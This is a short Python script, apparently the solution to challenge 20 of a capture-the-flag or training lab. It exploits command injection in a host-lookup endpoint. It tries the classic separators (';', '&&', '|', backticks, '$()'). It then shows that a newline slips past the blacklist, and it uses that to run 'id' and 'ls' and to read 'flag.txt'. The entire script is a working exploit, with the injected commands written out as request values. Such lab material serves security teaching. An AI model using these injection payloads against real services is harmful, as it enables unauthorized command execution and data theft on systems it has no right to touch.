"""20 Command injection: ; & | ` $ are filtered, but a newline still separates commands."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/tools/lookup"


def run(host):
    r = requests.get(URL, params={"host": host})
    return r.status_code, r.json()


step("Normal use")
show("localhost", run("localhost"))
step("Classic separators")
for p in ["x; id", "x && id", "x | id", "x `id`", "x $(id)"]:
    show(repr(p), run(p))
step("Newline (%0a) is not in the blacklist")
show("x\\nid", run("x\nid"))
code, body = run("x\nls")
show("x\\nls", body)
code, body = run("x\ncat flag.txt")
show("x\\ncat flag.txt", body)
done(find_flag(str(body)))
